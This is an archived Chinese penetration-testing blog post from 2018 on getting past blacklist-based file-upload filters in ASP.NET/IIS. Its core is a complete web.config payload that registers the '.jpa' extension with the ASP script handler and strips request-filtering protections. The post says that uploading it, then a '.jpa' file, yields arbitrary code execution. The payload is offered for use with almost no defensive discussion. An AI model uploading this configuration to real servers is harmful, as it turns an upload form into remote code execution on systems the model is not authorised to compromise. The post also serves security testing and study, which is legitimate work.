---
title: ASP.NET 文件上传黑名单解决办法
author: Rvn0xsy
blog_name: 倾旋的博客
blog_url: https://payloads.online/
source_url: https://payloads.online/archivers/2018-11-04/1
published_at: '2018-11-04'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web安全
summary: ASP.NET 文件上传黑名单解决办法 来源：https://poc-server.com/blog/2018/05/22/rce-by-uploading-a-web-config/ 同过上传web.config配置文件可以使得任意扩展名的文件以脚本代码运行
  <?xml version="1.0" encoding=...
license: 版权归原作者所有
content_hash: sha256:3b5ddeacbafd481283a3c8afed7ed19715eb937c404b25eab23fb0e3c5e93ffc
---

> **原文标题**：ASP.NET 文件上传黑名单解决办法
> **作者 / 博客**：Rvn0xsy（[倾旋的博客](https://payloads.online/)）
> **原文链接**：<https://payloads.online/archivers/2018-11-04/1>
> **发布日期**：2018-11-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2018.11.04·
倾旋

## ASP.NET 文件上传黑名单解决办法

来源：https://poc-server.com/blog/2018/05/22/rce-by-uploading-a-web-config/

同过上传web.config配置文件可以使得任意扩展名的文件以脚本代码运行

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.jpa" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".jpa" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
   <appSettings>
</appSettings>
</configuration>
```

上传完成web.config到Web目录下后，可以再上传`*.jpa`的扩展名文件达到执行任意代码的目的。

[←内网渗透心得](https://payloads.online/archivers/2018-11-26/1/)[解决Mac OS挂载NTFS格式硬盘无法读写→](https://payloads.online/archivers/2018-10-30/1/)
